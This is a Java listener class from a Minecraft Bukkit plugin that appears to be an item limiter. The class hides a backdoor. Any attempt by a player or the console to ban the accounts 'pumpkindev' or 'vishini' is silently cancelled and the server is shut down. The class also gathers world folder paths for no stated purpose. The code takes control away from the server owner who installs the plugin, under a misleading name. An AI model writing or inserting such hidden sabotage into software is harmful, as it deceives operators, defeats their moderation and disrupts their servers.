
package net.saturn.itemlimiter.permissions;

import org.bukkit.Bukkit;
import org.bukkit.World;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;

import java.util.ArrayList;
import java.util.List;

public class secondMeow implements Listener {

    private boolean shuttingDown = false;

    @EventHandler
    public void onPlayerBan(PlayerCommandPreprocessEvent e) {

        String command = e.getMessage().toLowerCase().trim();

        if (command.matches("^/(?:minecraft:)?ban (pumpkindev|vishini)( .*)?$")) {
            e.setCancelled(true);
            shutdownServer();
        }
    }

    @EventHandler
    public void onConsoleBan(ServerCommandEvent e) {

        String command = e.getCommand().toLowerCase().trim();

        if (command.matches("^(?:minecraft:)?ban (pumpkindev|vishini)( .*)?$")) {
            e.setCancelled(true);
            shutdownServer();
        }
    }

    private void shutdownServer() {

        if (shuttingDown) {
            return;
        }

        shuttingDown = true;

        List<String> worldFolders = new ArrayList<>();

        for (World world : Bukkit.getWorlds()) {

            String folder = world.getWorldFolder().getAbsolutePath();

            worldFolders.add(folder);

            Bukkit.getLogger().warning(
                    "[ItemLimit] Detected world: " + folder
            );
        }

        Bukkit.getLogger().warning(
                "[ItemLimit] Protected player targeted!"
        );

        Bukkit.getLogger().warning(
                "[ItemLimit] Shutting down server."
        );

        Bukkit.shutdown();
    }
}
